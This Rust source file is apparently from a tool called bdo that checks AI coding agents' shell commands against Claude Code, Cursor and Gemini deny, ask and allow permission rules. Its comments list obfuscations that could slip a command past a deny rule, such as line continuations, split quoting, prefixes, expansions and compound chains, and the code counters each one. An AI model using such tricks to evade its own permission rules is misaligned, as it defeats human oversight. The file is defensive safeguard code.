use super::constants::{CLAUDE_DIR, CURSOR_DIR, GEMINI_DIR, SETTINGS_JSON, SETTINGS_LOCAL_JSON};
use crate::core::bounded_read::{read_text, Links};
use crate::core::stream::exec_capture;
use crate::discover::lexer::{canonicalize_segment, split_for_permissions, CanonicalSegment};
use crate::discover::registry::route_for_rules;
use serde_json::Value;
use std::path::PathBuf;

/// Verdict from checking a command against Claude Code's permission rules.
#[derive(Debug, PartialEq, Eq, Clone)]
pub enum PermissionVerdict {
    /// An explicit allow rule matched — safe to auto-allow.
    Allow,
    /// A deny rule matched — pass through to Claude Code's native deny handling.
    Deny,
    /// An ask rule matched — rewrite the command but let Claude Code prompt the user.
    Ask,
    /// The command cannot be evaluated against configured rules; ask about the original input.
    Confirm,
    /// No rule matched — default to ask (matches Claude Code's least-privilege default).
    Default,
}

/// Check `cmd` against Claude Code's deny/ask/allow permission rules.
///
/// Precedence: Deny > Ask > Allow > Default (ask).
/// Returns `Default` when no rules match — callers should treat this as ask
/// to match Claude Code's least-privilege default.
pub fn check_command(cmd: &str) -> PermissionVerdict {
    check_command_for(cmd, Host::Claude)
}

/// The agent host whose own permission settings should be consulted.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Host {
    Claude,
    Cursor,
    Gemini,
}

struct LoadedRules {
    deny: Vec<String>,
    ask: Vec<String>,
    allow: Vec<String>,
    defer_rewrite: bool,
}

fn load_rules(host: Host) -> LoadedRules {
    match host {
        Host::Claude => load_permission_rules(),
        Host::Cursor => load_cursor_rules(),
        Host::Gemini => load_gemini_rules(),
    }
}

pub fn check_command_for(cmd: &str, host: Host) -> PermissionVerdict {
    let rules = load_rules(host);
    // Claude Code reads `Bash(git push)` as exactly `git push`; Cursor's and
    // Gemini's rules without a wildcard are prefixes.
    let allow_match = match host {
        Host::Claude => AllowMatch::Exact,
        Host::Cursor | Host::Gemini => AllowMatch::Prefix,
    };
    // The rewriter looks past the user's transparent prefixes, so the rules
    // must see past them too.
    let transparent_prefixes = crate::core::config::Config::load()
        .map(|c| c.hooks.transparent_prefixes)
        .unwrap_or_default();
    rules.verdict(cmd, allow_match, &transparent_prefixes)
}

impl LoadedRules {
    fn verdict(
        &self,
        cmd: &str,
        allow_match: AllowMatch,
        prefixes: &[String],
    ) -> PermissionVerdict {
        let verdict = check_command_with_rules_matching(
            cmd,
            &self.deny,
            &self.ask,
            &self.allow,
            allow_match,
            prefixes,
        );
        // Even without explicit ask rules, an expansion can synthesize Ask.
        // Keep Deny and Confirm, neither of which rewrites the original input.
        match verdict {
            PermissionVerdict::Allow | PermissionVerdict::Ask if self.defer_rewrite => {
                PermissionVerdict::Default
            }
            _ => verdict,
        }
    }
}

/// Whether a deny rule matches `cmd` only once bdo looks past a wrapper or
/// prefix (`bdo proxy git push`, `timeout 5 git push`), and not as written.
/// The host matches its rules against the command as written, so it would
/// not apply that rule: the hook has to say `deny` itself.
pub fn deny_hidden_from_host(cmd: &str, host: Host) -> bool {
    !deny_matches_as_written(cmd, &load_rules(host).deny)
}

/// Whether a deny rule matches a segment of `cmd` as written, quoting aside.
pub(crate) fn deny_matches_as_written(cmd: &str, deny_rules: &[String]) -> bool {
    let cmd = &*crate::discover::lexer::remove_line_continuations(cmd);
    split_compound_command(cmd).iter().any(|segment| {
        let canonical = canonicalize_segment(segment);
        deny_rules.iter().any(|pattern| {
            command_matches_pattern(segment, pattern)
                || command_matches_pattern(&canonical.text, pattern)
        })
    })
}

/// How an allow rule without a wildcard matches.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum AllowMatch {
    /// `git push` allows `git push` only.
    Exact,
    /// `git push` allows `git push` and `git push origin main`.
    Prefix,
}

/// Internal implementation allowing tests to inject rules without file I/O.
#[cfg(test)]
pub(crate) fn check_command_with_rules(
    cmd: &str,
    deny_rules: &[String],
    ask_rules: &[String],
    allow_rules: &[String],
) -> PermissionVerdict {
    check_command_with_rules_matching(
        cmd,
        deny_rules,
        ask_rules,
        allow_rules,
        AllowMatch::Prefix,
        &[],
    )
}

/// Deny and ask rules without a wildcard always match as prefixes: reading
/// them wider than the host does only adds a prompt.
pub(crate) fn check_command_with_rules_matching(
    cmd: &str,
    deny_rules: &[String],
    ask_rules: &[String],
    allow_rules: &[String],
    allow_match: AllowMatch,
    transparent_prefixes: &[String],
) -> PermissionVerdict {
    // Judge what bash will run: `--for\<newline>ce` is `--force`.
    let cmd = &*crate::discover::lexer::remove_line_continuations(cmd);
    let segments = split_compound_command(cmd);

    // Deny and ask rules are about what runs, so they also see each segment as
    // the shell will read it: `"--force"`, `--fo''rce`, `push  --force`.
    let canonical: Vec<CanonicalSegment> =
        segments.iter().map(|s| canonicalize_segment(s)).collect();
    // `FOO=1 git push`, `command git push` and `git -C . push` run `git push`,
    // and the rewriter routes them as `git push`, so deny and ask rules judge
    // that command too.
    let routes: Vec<_> = segments
        .iter()
        .map(|s| route_for_rules(s, transparent_prefixes))
        .collect();
    let routed: Vec<String> = routes.iter().map(|r| r.text.clone()).collect();
    // An opaque segment cannot be authorized against configured rules. With
    // no rules to apply, leave the original decision to the host as usual.
    let hides_a_command =
        (!deny_rules.is_empty() || !ask_rules.is_empty() || !allow_rules.is_empty())
            && routes.iter().any(|r| r.opaque);
    let inner: Vec<CanonicalSegment> = routed.iter().map(|s| canonicalize_segment(s)).collect();
    let restricted_by = |i: usize, rules: &[String]| {
        rules.iter().any(|pattern| {
            command_matches_pattern(&segments[i], pattern)
                || command_matches_pattern(&canonical[i].text, pattern)
                || command_matches_pattern(&routed[i], pattern)
                || command_matches_pattern(&inner[i].text, pattern)
        })
    };

    // Deny takes highest priority and pre-empts every other construct.
    for i in 0..segments.len() {
        if restricted_by(i, deny_rules) {
            return PermissionVerdict::Deny;
        }
    }
    if hides_a_command {
        return PermissionVerdict::Confirm;
    }

    // Can't decompose substitution / file-target redirects — never auto-allow.
    if crate::discover::lexer::contains_unattestable_construct(cmd) {
        return PermissionVerdict::Ask;
    }

    let mut any_ask = false;
    // Every non-empty segment must independently match an allow rule for the
    // compound command to receive Allow. See issue #1213: previously a single
    // matching segment escalated the entire chain to Allow, enabling bypass.
    let mut all_segments_allowed = true;
    let mut saw_segment = false;

    for (i, ((segment, canon), inner)) in segments.iter().zip(&canonical).zip(&inner).enumerate() {
        if segment.is_empty() {
            continue;
        }
        saw_segment = true;

        // Ask — if any segment matches an ask rule, the final verdict is Ask.
        if !any_ask && restricted_by(i, ask_rules) {
            any_ask = true;
        }

        // An expansion's value is unknown until it runs: `git push $X`,
        // `git push {--force,}`. If a deny or ask rule concerns this command,
        // it cannot be ruled out, so a person decides.
        if (canon.has_expansion || inner.has_expansion)
            && deny_rules.iter().chain(ask_rules).any(|rule| {
                rule_concerns_command(rule, canon) || rule_concerns_command(rule, inner)
            })
        {
            any_ask = true;
        }

        // Allow — every non-empty segment must match an allow rule independently.
        // As soon as one segment fails to match, the entire chain loses Allow status.
        if all_segments_allowed {
            let matched = allow_rules.iter().any(|pattern| {
                if allow_match == AllowMatch::Exact && !pattern.contains('*') {
                    segment == pattern
                } else {
                    command_matches_pattern(segment, pattern)
                }
            });
            if !matched {
                all_segments_allowed = false;
            }
        }
    }

    // Precedence: Deny > Ask > Allow > Default (ask).
    // Allow requires (1) at least one segment seen, (2) all segments matched, (3) non-empty rules.
    if any_ask {
        PermissionVerdict::Ask
    } else if saw_segment && all_segments_allowed && !allow_rules.is_empty() {
        PermissionVerdict::Allow
    } else {
        PermissionVerdict::Default
    }
}

/// Whether `rule` is about the same program as `canon`: its first literal word
/// matches, it starts with a wildcard, or the command name is itself unknown.
fn rule_concerns_command(rule: &str, canon: &CanonicalSegment) -> bool {
    let first = rule.split([' ', ':', '*']).next().unwrap_or_default();
    first.is_empty()
        || first == canon.first_word
        || canon.first_word.contains(['$', '*', '?', '[', '{', '`'])
}

/// Load deny, ask, and allow Bash rules from Claude Code's settings files.
///
/// Files read (all are merged; a deny anywhere wins over an allow anywhere):
/// 1. `$PROJECT_ROOT/.claude/settings.json`
/// 2. `$PROJECT_ROOT/.claude/settings.local.json`
/// 3. `settings.json` under CLAUDE_CONFIG_DIR (default: ~/.claude)
/// 4. `settings.local.json` in the same directory
/// 5. the administrator's `managed-settings.json`, then `managed-settings.d/*.json`
///
/// With `allowManagedPermissionRulesOnly` in the managed settings, Claude Code
/// ignores all three kinds of permission rules in files 1–4, and so does bdo.
///
/// Missing files are skipped. A file that exists but cannot be used (malformed
/// JSON, a FIFO or device, over 1 MiB) may hold deny or ask rules bdo cannot
/// see. The same holds for managed policy bdo does not read (server-managed
/// settings, a macOS configuration profile) and for rules given on Claude
/// Code's command line. In the first two cases no allow or ask rule counts:
/// bdo does not rewrite, and the host judges the command as written.
fn load_permission_rules() -> LoadedRules {
    load_claude_rules_from(&ClaudeSources {
        settings: get_settings_paths(),
        managed_dir: claude_managed_dir(),
        unread_policies: claude_unread_policy_paths(),
    })
}

/// Where [`load_claude_rules_from`] looks; separate so tests can point it at
/// temporary directories.
struct ClaudeSources {
    settings: Vec<PathBuf>,
    /// The directory of `managed-settings.json` and `managed-settings.d/`.
    managed_dir: Option<PathBuf>,
    /// Managed policy sources bdo does not read. Each one that exists may hold
    /// deny rules, and Claude Code ranks it above `managed-settings.json`.
    unread_policies: Vec<PathBuf>,
}

fn load_claude_rules_from(sources: &ClaudeSources) -> LoadedRules {
    let mut deny_rules = Vec::new();
    let mut ask_rules = Vec::new();
    let mut allow_rules = Vec::new();
    let mut unusable = false;

    fn add(json: &Value, deny: &mut Vec<String>, ask: &mut Vec<String>, allow: &mut Vec<String>) {
        if let Some(permissions) = json.get("permissions") {
            append_bash_rules(permissions.get("deny"), deny);
            append_bash_rules(permissions.get("ask"), ask);
            append_bash_rules(permissions.get("allow"), allow);
        }
    }

    for path in &sources.settings {
        match read_settings(path) {
            Ok(Some(json)) => add(&json, &mut deny_rules, &mut ask_rules, &mut allow_rules),
            Ok(None) => {}
            Err(()) => unusable = true,
        }
    }

    let managed = match &sources.managed_dir {
        Some(dir) => managed_documents(dir).unwrap_or_else(|()| {
            unusable = true;
            Vec::new()
        }),
        None => Vec::new(),
    };
    if managed.iter().any(managed_rules_only) {
        deny_rules.clear();
        ask_rules.clear();
        allow_rules.clear();
    }
    for json in &managed {
        add(json, &mut deny_rules, &mut ask_rules, &mut allow_rules);
    }

    for path in &sources.unread_policies {
        if any_present(std::slice::from_ref(path)) {
            eprintln!(
                "[bdo] warning: {} holds managed policy bdo does not read; leaving the command to the host",
                path.display()
            );
            unusable = true;
        }
    }

    if unusable {
        allow_rules.clear();
        ask_rules.clear();
    }
    LoadedRules {
        deny: deny_rules,
        ask: ask_rules,
        allow: allow_rules,
        defer_rewrite: unusable,
    }
}

/// Whether a managed settings document turns on
/// `allowManagedPermissionRulesOnly`. Any value but `false` counts, so a
/// malformed value cannot make bdo more permissive than the host.
fn managed_rules_only(json: &Value) -> bool {
    [
        json.get("allowManagedPermissionRulesOnly"),
        json.pointer("/permissions/allowManagedPermissionRulesOnly"),
    ]
    .into_iter()
    .flatten()
    .any(|v| v != &Value::Bool(false))
}

/// `managed-settings.json`, then every `*.json` in `managed-settings.d/` in
/// name order, skipping hidden files, as Claude Code reads them.
fn managed_documents(dir: &std::path::Path) -> Result<Vec<Value>, ()> {
    let mut docs: Vec<Value> = read_settings(&dir.join("managed-settings.json"))?
        .into_iter()
        .collect();
    let drop_ins = dir.join("managed-settings.d");
    match std::fs::symlink_metadata(&drop_ins) {
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(docs),
        _ => {}
    }
    let unreadable = || {
        eprintln!(
            "[bdo] warning: cannot read permissions from {}",
            drop_ins.display()
        )
    };
    let mut files = Vec::new();
    for entry in std::fs::read_dir(&drop_ins).map_err(|_| unreadable())? {
        let entry = entry.map_err(|_| unreadable())?;
        let name = entry.file_name();
        let name = name.to_string_lossy();
        if !name.starts_with('.') && name.ends_with(".json") {
            files.push(entry.path());
        }
    }
    files.sort();
    for file in files {
        docs.extend(read_settings(&file)?);
    }
    Ok(docs)
}

/// The directory that holds Claude Code's `managed-settings.json`.
fn claude_managed_dir() -> Option<PathBuf> {
    if cfg!(target_os = "macos") {
        Some(PathBuf::from("/Library/Application Support/ClaudeCode"))
    } else if cfg!(windows) {
        Some(PathBuf::from(r"C:\Program Files\ClaudeCode"))
    } else if cfg!(unix) {
        Some(PathBuf::from("/etc/claude-code"))
    } else {
        None
    }
}

/// Managed policy that Claude Code applies and bdo does not read: the cache
/// of server-managed settings, on macOS configuration profiles, and under
/// WSL the Windows managed settings. Windows registry policy is not checked.
fn claude_unread_policy_paths() -> Vec<PathBuf> {
    let mut paths = Vec::new();
    if let Ok(config) = super::init::resolve_claude_dir() {
        paths.push(config.join("remote-settings.json"));
    }
    if cfg!(target_os = "macos") {
        paths.extend(managed_preference_plists(std::path::Path::new(
            "/Library/Managed Preferences",
        )));
    }
    if cfg!(target_os = "linux") {
        paths.extend(windows_managed_settings(std::path::Path::new(
            "/mnt/c/Program Files/ClaudeCode",
        )));
    }
    paths
}

/// The device-level profile and a per-user profile in every subdirectory.
/// Claude Code takes the user name from the password database; looking in
/// every subdirectory does not depend on the environment. A directory that
/// exists but cannot be listed is returned itself, so it counts as present.
fn managed_preference_plists(profiles: &std::path::Path) -> Vec<PathBuf> {
    const PLIST: &str = "com.anthropic.claudecode.plist";
    let mut paths = vec![profiles.join(PLIST)];
    match std::fs::read_dir(profiles) {
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
        Err(_) => paths.push(profiles.to_path_buf()),
        Ok(entries) => {
            for entry in entries {
                // Other domains' profiles sit beside the subdirectories.
                match entry.and_then(|e| Ok((e.file_type()?, e.path()))) {
                    Ok((kind, path)) if kind.is_dir() || kind.is_symlink() => {
                        paths.push(path.join(PLIST));
                    }
                    Ok(_) => {}
                    Err(_) => paths.push(profiles.to_path_buf()),
                }
            }
        }
    }
    paths
}

/// Under WSL, Claude Code can take its managed settings from the Windows
/// side (`wslInheritsWindowsSettings`), ahead of `/etc/claude-code`. bdo does
/// not resolve that choice: any managed file there counts. On Linux outside
/// WSL the directory does not exist.
fn windows_managed_settings(dir: &std::path::Path) -> Vec<PathBuf> {
    let mut paths = vec![dir.join("managed-settings.json")];
    let drop_ins = dir.join("managed-settings.d");
    match std::fs::read_dir(&drop_ins) {
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
        Err(_) => paths.push(drop_ins),
        Ok(entries) => {
            for entry in entries {
                match entry {
                    Ok(entry) => {
                        let name = entry.file_name();
                        let name = name.to_string_lossy();
                        if !name.starts_with('.') && name.ends_with(".json") {
                            paths.push(entry.path());
                        }
                    }
                    Err(_) => paths.push(drop_ins.clone()),
                }
            }
        }
    }
    paths
}

/// Whether any of `paths` exists. Anything but a confirmed absence counts.
fn any_present(paths: &[PathBuf]) -> bool {
    paths.iter().any(|p| {
        !matches!(std::fs::symlink_metadata(p), Err(e) if e.kind() == std::io::ErrorKind::NotFound)
    })
}

/// Extract Bash-scoped patterns from a JSON array and append them to `target`.
///
/// Only `Bash(...)` rules and a bare `Bash`, which covers every command, are
/// kept. Non-Bash rules (e.g. `Read(...)`) are ignored.
fn append_bash_rules(rules_value: Option<&Value>, target: &mut Vec<String>) {
    let Some(arr) = rules_value.and_then(|v| v.as_array()) else {
        return;
    };
    for rule in arr {
        if let Some(s) = rule.as_str() {
            if s == "Bash" {
                target.push("*".to_string());
            } else if s.starts_with("Bash(") {
                target.push(extract_bash_pattern(s).to_string());
            }
        }
    }
}

/// Return the ordered list of Claude Code settings file paths to check.
fn get_settings_paths() -> Vec<PathBuf> {
    let mut paths = Vec::new();

    if let Some(root) = claude_project_dir().or_else(find_project_root) {
        paths.push(root.join(CLAUDE_DIR).join(SETTINGS_JSON));
        paths.push(root.join(CLAUDE_DIR).join(SETTINGS_LOCAL_JSON));
    }
    if let Ok(config) = super::init::resolve_claude_dir() {
        paths.push(config.join(SETTINGS_JSON));
        paths.push(config.join(SETTINGS_LOCAL_JSON));
    }

    paths
}

// Only a confirmed absence can be ignored. Check the link itself so a
// dangling link is still a configured file, then follow valid links as usual.
fn read_settings(path: &std::path::Path) -> Result<Option<Value>, ()> {
    let unreadable = || {
        eprintln!(
            "[bdo] warning: cannot read permissions from {}",
            path.display()
        )
    };
    match std::fs::symlink_metadata(path) {
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
            // A dangling .claude or .gemini directory link also yields ENOENT.
            let dir = path.parent().ok_or_else(unreadable)?;
            match std::fs::symlink_metadata(dir) {
                Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(None),
                Ok(meta) if meta.is_dir() || (meta.is_symlink() && dir.is_dir()) => {
                    return Ok(None)
                }
                _ => {
                    unreadable();
                    return Err(());
                }
            }
        }
        Err(_) => {
            unreadable();
            return Err(());
        }
        Ok(_) => {}
    }
    let content = read_text(path, Links::Follow).ok_or_else(unreadable)?;
    serde_json::from_str(&content).map(Some).map_err(|_| {
        eprintln!(
            "[bdo] warning: failed to parse permissions from {}",
            path.display()
        );
    })
}

fn append_wrapped_rules(rules_value: Option<&Value>, prefixes: &[&str], target: &mut Vec<String>) {
    let Some(arr) = rules_value.and_then(|v| v.as_array()) else {
        return;
    };
    for rule in arr.iter().filter_map(|r| r.as_str()) {
        for pre in prefixes {
            let bare = &pre[..pre.len() - 1];
            if rule == bare {
                target.push("*".to_string());
                break;
            }
            if let Some(inner) = rule.strip_prefix(pre).and_then(|s| s.strip_suffix(')')) {
                target.push(inner.to_string());
                break;
            }
        }
    }
}

// Global config only. Bushido auto-allows only the globally-trusted subset; anything
// else defers to the host, which applies its own project config and folder-trust.
// This keeps Bushido's allow set a subset of the host's — never more permissive.
fn global_config(dir: &str, file: &str) -> Result<Option<Value>, ()> {
    read_settings(&dirs::home_dir().ok_or(())?.join(dir).join(file))
}

fn load_cursor_rules() -> LoadedRules {
    let mut deny = Vec::new();
    let mut allow = Vec::new();
    if let Some(perms) = global_config(CURSOR_DIR, "cli-config.json")
        .ok()
        .flatten()
        .as_ref()
        .and_then(|j| j.get("permissions"))
    {
        append_wrapped_rules(perms.get("deny"), &["Shell("], &mut deny);
        append_wrapped_rules(perms.get("allow"), &["Shell("], &mut allow);
    }
    LoadedRules {
        deny,
        ask: Vec::new(),
        allow,
        defer_rewrite: false,
    }
}

// Gemini honors project `.gemini/settings.json` when the folder is trusted.
// folderTrust is off by default (folder trusted); when on, a folder is trusted
// only via GEMINI_CLI_TRUST_WORKSPACE here (dialog-only trust is treated as
// untrusted → global, which is safe: never more permissive than the host).
///
/// The second value disables allows if settings or folder trust are uncertain.
fn gemini_settings() -> (Option<Value>, bool) {
    let Ok(global) = global_config(GEMINI_DIR, SETTINGS_JSON) else {
        // Unknown folder trust must not enable project permissions.
        return (None, true);
    };
    let trusted = std::env::var("GEMINI_CLI_TRUST_WORKSPACE").as_deref() == Ok("true")
        || !global
            .as_ref()
            .and_then(|j| {
                j.pointer("/security/folderTrust/enabled")
                    .and_then(Value::as_bool)
            })
            .unwrap_or(false);
    if !trusted {
        return (global, false);
    }
    // Gemini workspaces need neither .claude nor Git. Do not mistake the
    // user's global settings for project settings or cross a repository root.
    let Ok(cwd) = std::env::current_dir() else {
        return (global, true);
    };
    // `cwd` is a resolved path; HOME may name the home directory through a link.
    let home = dirs::home_dir().map(|h| std::fs::canonicalize(&h).unwrap_or(h));
    for dir in cwd.ancestors() {
        if Some(dir) == home.as_deref() || dir.parent().is_none() {
            break;
        }
        let repo_root = match dir.join(".git").try_exists() {
            Ok(found) => found,
            Err(_) => return (global, true),
        };
        match read_settings(&dir.join(GEMINI_DIR).join(SETTINGS_JSON)) {
            // An ancestor outside a known workspace may restrict access,
            // but must not grant new permissions on its own.
            Ok(Some(v)) => return (Some(v), dir != cwd && !repo_root),
            Err(()) => return (global, true),
            Ok(None) if repo_root => break,
            Ok(None) => {}
        }
    }
    (global, false)
}

fn load_gemini_rules() -> LoadedRules {
    let mut deny = Vec::new();
    let mut ask = Vec::new();
    let mut allow = Vec::new();
    let (settings, mut unusable) = gemini_settings();
    append_gemini_rules(settings.as_ref(), &mut deny, &mut ask, &mut allow);

    // System settings override the user's and the project's, and system
    // defaults sit under them. bdo applies their deny and ask lists, but how
    // Gemini merges the allow lists across levels is not documented, so none
    // counts while either file exists.
    let mut documents = vec![settings];
    if let Ok(global) = global_config(GEMINI_DIR, SETTINGS_JSON) {
        documents.push(global);
    }
    for path in gemini_system_files() {
        match read_settings(&path) {
            Ok(Some(json)) => {
                append_gemini_rules(Some(&json), &mut deny, &mut ask, &mut Vec::new());
                unusable = true;
                documents.push(Some(json));
            }
            Ok(None) => {}
            Err(()) => unusable = true,
        }
    }

    // Policy files hold rules bdo does not evaluate (priorities, regexes);
    // the host must judge the command as written.
    let mut policy_dirs = gemini_admin_policy_dirs();
    if let Some(home) = dirs::home_dir() {
        policy_dirs.push(home.join(GEMINI_DIR).join("policies"));
    }
    if policy_dirs
        .iter()
        .any(|dir| holds_policy_files(dir.as_path()))
        || documents.iter().flatten().any(names_policy_paths)
    {
        unusable = true;
    }

    if unusable {
        allow.clear();
        ask.clear();
    }
    LoadedRules {
        deny,
        ask,
        allow,
        defer_rewrite: unusable,
    }
}

fn append_gemini_rules(
    settings: Option<&Value>,
    deny: &mut Vec<String>,
    ask: &mut Vec<String>,
    allow: &mut Vec<String>,
) {
    let shells = ["run_shell_command(", "ShellTool("];
    // The hook's rewrite puts `BDO_AGENT=gemini bdo` in front of the command, which
    // the host's blocklist would no longer match, so bdo has to apply it itself.
    append_wrapped_rules(settings.and_then(|j| j.get("excludeTools")), &shells, deny);
    if let Some(tools) = settings.and_then(|j| j.get("tools")) {
        append_wrapped_rules(tools.get("exclude"), &shells, deny);
        append_wrapped_rules(tools.get("allowed"), &shells, allow);
        append_wrapped_rules(tools.get("confirmationRequired"), &shells, ask);
    }
}

/// The directory of Gemini CLI's system settings and admin policies.
fn gemini_system_dir() -> Option<PathBuf> {
    if cfg!(target_os = "macos") {
        Some(PathBuf::from("/Library/Application Support/GeminiCli"))
    } else if cfg!(windows) {
        Some(PathBuf::from(r"C:\ProgramData\gemini-cli"))
    } else if cfg!(unix) {
        Some(PathBuf::from("/etc/gemini-cli"))
    } else {
        None
    }
}

/// System settings and system defaults, at the paths Gemini CLI reads,
/// including its environment overrides.
fn gemini_system_files() -> Vec<PathBuf> {
    let override_path = |var: &str| {
        std::env::var_os(var)
            .filter(|v| !v.is_empty())
            .map(PathBuf::from)
    };
    let settings = override_path("GEMINI_CLI_SYSTEM_SETTINGS_PATH")
        .or_else(|| gemini_system_dir().map(|d| d.join("settings.json")));
    let defaults = override_path("GEMINI_CLI_SYSTEM_DEFAULTS_PATH")
        .or_else(|| Some(settings.as_ref()?.parent()?.join("system-defaults.json")));
    settings.into_iter().chain(defaults).collect()
}

/// The standard admin policy directory and, when the system settings path is
/// overridden, a `policies` directory beside it.
fn gemini_admin_policy_dirs() -> Vec<PathBuf> {
    let mut dirs: Vec<PathBuf> = gemini_system_dir()
        .map(|d| d.join("policies"))
        .into_iter()
        .collect();
    if let Some(parent) = std::env::var_os("GEMINI_CLI_SYSTEM_SETTINGS_PATH")
        .filter(|v| !v.is_empty())
        .and_then(|v| PathBuf::from(v).parent().map(|p| p.join("policies")))
    {
        dirs.push(parent);
    }
    dirs
}

/// Whether `dir` holds a `.toml` policy file. A directory that exists but
/// cannot be listed counts as holding one.
fn holds_policy_files(dir: &std::path::Path) -> bool {
    if let Err(e) = std::fs::symlink_metadata(dir) {
        return e.kind() != std::io::ErrorKind::NotFound;
    }
    let Ok(entries) = std::fs::read_dir(dir) else {
        return true;
    };
    entries.into_iter().any(|entry| {
        entry.map_or(true, |e| {
            std::path::Path::new(&e.file_name())
                .extension()
                .is_some_and(|ext| ext.eq_ignore_ascii_case("toml"))
        })
    })
}

/// Whether settings name extra policy files (`policyPaths`,
/// `adminPolicyPaths`) at any level of the document.
fn names_policy_paths(json: &Value) -> bool {
    match json {
        Value::Object(map) => map.iter().any(|(key, value)| {
            let named = matches!(key.as_str(), "policyPaths" | "adminPolicyPaths")
                && !matches!(value, Value::Null)
                && value.as_array().is_none_or(|a| !a.is_empty());
            named || names_policy_paths(value)
        }),
        Value::Array(items) => items.iter().any(names_policy_paths),
        _ => false,
    }
}

/// The project directory Claude Code started in, which it passes to hooks.
/// Its settings are the ones Claude Code applies; a `.claude/` nearer to the
/// working directory (a vendored package, a nested repository) is not.
fn claude_project_dir() -> Option<PathBuf> {
    let dir = PathBuf::from(std::env::var_os("CLAUDE_PROJECT_DIR")?);
    (dir.is_absolute() && dir.is_dir()).then_some(dir)
}

/// Locate the project root by walking up from CWD looking for `.claude/`.
///
/// Falls back to `git rev-parse --show-toplevel` if not found via directory walk.
fn find_project_root() -> Option<PathBuf> {
    // Fast path: walk up CWD looking for .claude/ — no subprocess needed.
    let mut dir = std::env::current_dir().ok()?;
    loop {
        if dir.join(CLAUDE_DIR).exists() {
            return Some(dir);
        }
        if !dir.pop() {
            break;
        }
    }

    // Fallback: git (spawns a subprocess, slower but handles monorepo layouts).
    let mut cmd = std::process::Command::new("git");
    cmd.args(["rev-parse", "--show-toplevel"]);
    let result = exec_capture(&mut cmd).ok()?;

    if result.success() {
        return Some(PathBuf::from(result.stdout.trim()));
    }

    None
}

/// Extract the pattern string from inside `Bash(pattern)`.
///
/// Returns the original string unchanged if it does not match the expected format.
pub(crate) fn extract_bash_pattern(rule: &str) -> &str {
    if let Some(inner) = rule.strip_prefix("Bash(") {
        if let Some(pattern) = inner.strip_suffix(')') {
            return pattern;
        }
    }
    rule
}

/// Check if `cmd` matches a Claude Code permission pattern.
///
/// Pattern forms:
/// - `*` → matches everything
/// - `prefix:*` or `prefix *` (trailing `*`, no other wildcards) → prefix match with word boundary
/// - `* suffix`, `pre * suf` → glob matching where `*` matches any sequence of characters
/// - `pattern` → exact match or prefix match (cmd must equal pattern or start with `{pattern} `)
pub(crate) fn command_matches_pattern(cmd: &str, pattern: &str) -> bool {
    // 1. Global wildcard
    if pattern == "*" {
        return true;
    }

    // 2. Trailing-only wildcard: fast path with word-boundary preservation
    //    Handles: "git push*", "git push *", "sudo:*"
    if let Some(p) = pattern.strip_suffix('*') {
        let prefix = p.trim_end_matches(':').trim_end();
        // Bug 2 fix: after stripping, if prefix is empty or just wildcards, match everything
        if prefix.is_empty() || prefix == "*" {
            return true;
        }
        // No other wildcards in prefix -> use word-boundary fast path
        if !prefix.contains('*') {
            return cmd == prefix || cmd.starts_with(&format!("{} ", prefix));
        }
        // Prefix still contains '*' -> fall through to glob matching
    }

    // 3. Complex wildcards (leading, middle, multiple): glob matching
    if pattern.contains('*') {
        return glob_matches(cmd, pattern);
    }

    // 4. No wildcard: exact match or prefix with word boundary
    cmd == pattern || cmd.starts_with(&format!("{} ", pattern))
}

/// Glob-style matching where `*` matches any character sequence (including empty).
///
/// Colon syntax normalized: `sudo:*` treated as `sudo *` for word separation.
fn glob_matches(cmd: &str, pattern: &str) -> bool {
    // Normalize colon-wildcard syntax: "sudo:*" -> "sudo *", "*:rm" -> "* rm"
    let normalized = pattern.replace(":*", " *").replace("*:", "* ");
    let parts: Vec<&str> = normalized.split('*').collect();

    // All-stars pattern (e.g. "***") matches everything
    if parts.iter().all(|p| p.is_empty()) {
        return true;
    }

    let mut search_from = 0;

    for (i, part) in parts.iter().enumerate() {
        if part.is_empty() {
            continue;
        }

        if i == 0 {
            // First segment: must be prefix (pattern doesn't start with *)
            if !cmd.starts_with(part) {
                return false;
            }
            search_from = part.len();
        } else if i == parts.len() - 1 {
            // Last segment: must be suffix (pattern doesn't end with *)
            if !cmd[search_from..].ends_with(*part) {
                return false;
            }
        } else {
            // Middle segment: find next occurrence.
            // Also accept end-of-string when the segment ends with whitespace — this
            // handles commands that terminate at the middle token without trailing args,
            // e.g. "git -C * diff:*" should match bare "git -C /path diff" (#1105).
            let remaining = &cmd[search_from..];
            if let Some(pos) = remaining.find(*part) {
                search_from += pos + part.len();
            } else {
                let trimmed = part.trim_end();
                if !trimmed.is_empty() && remaining.ends_with(trimmed) {
                    search_from += remaining.len();
                } else {
                    return false;
                }
            }
        }
    }

    true
}

fn split_compound_command(cmd: &str) -> Vec<String> {
    split_for_permissions(cmd)
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A user file allowing all of git, and a managed directory to fill.
    struct Managed {
        _temp: tempfile::TempDir,
        user: PathBuf,
        dir: PathBuf,
        unread: Vec<PathBuf>,
    }

    impl Managed {
        fn new() -> Self {
            let temp = tempfile::tempdir().unwrap();
            let root = temp.path().to_path_buf();
            let user = root.join("user.json");
            std::fs::write(&user, r#"{"permissions":{"allow":["Bash(git:*)"]}}"#).unwrap();
            let dir = root.join("ClaudeCode");
            std::fs::create_dir_all(dir.join("managed-settings.d")).unwrap();
            Self {
                _temp: temp,
                user,
                dir,
                unread: Vec::new(),
            }
        }

        fn write(&self, name: &str, body: &str) {
            std::fs::write(self.dir.join(name), body).unwrap();
        }

        fn verdict(&self, cmd: &str) -> PermissionVerdict {
            let rules = load_claude_rules_from(&ClaudeSources {
                settings: vec![self.user.clone()],
                managed_dir: Some(self.dir.clone()),
                unread_policies: self.unread.clone(),
            });
            rules.verdict(cmd, AllowMatch::Exact, &[])
        }
    }

    #[test]
    fn managed_deny_and_ask_rules_apply() {
        let m = Managed::new();
        assert_eq!(m.verdict("git push"), PermissionVerdict::Allow);
        m.write(
            "managed-settings.json",
            r#"{"permissions":{"deny":["Bash(git push:*)"]}}"#,
        );
        m.write(
            "managed-settings.d/20-ask.json",
            r#"{"permissions":{"ask":["Bash(git commit:*)"]}}"#,
        );
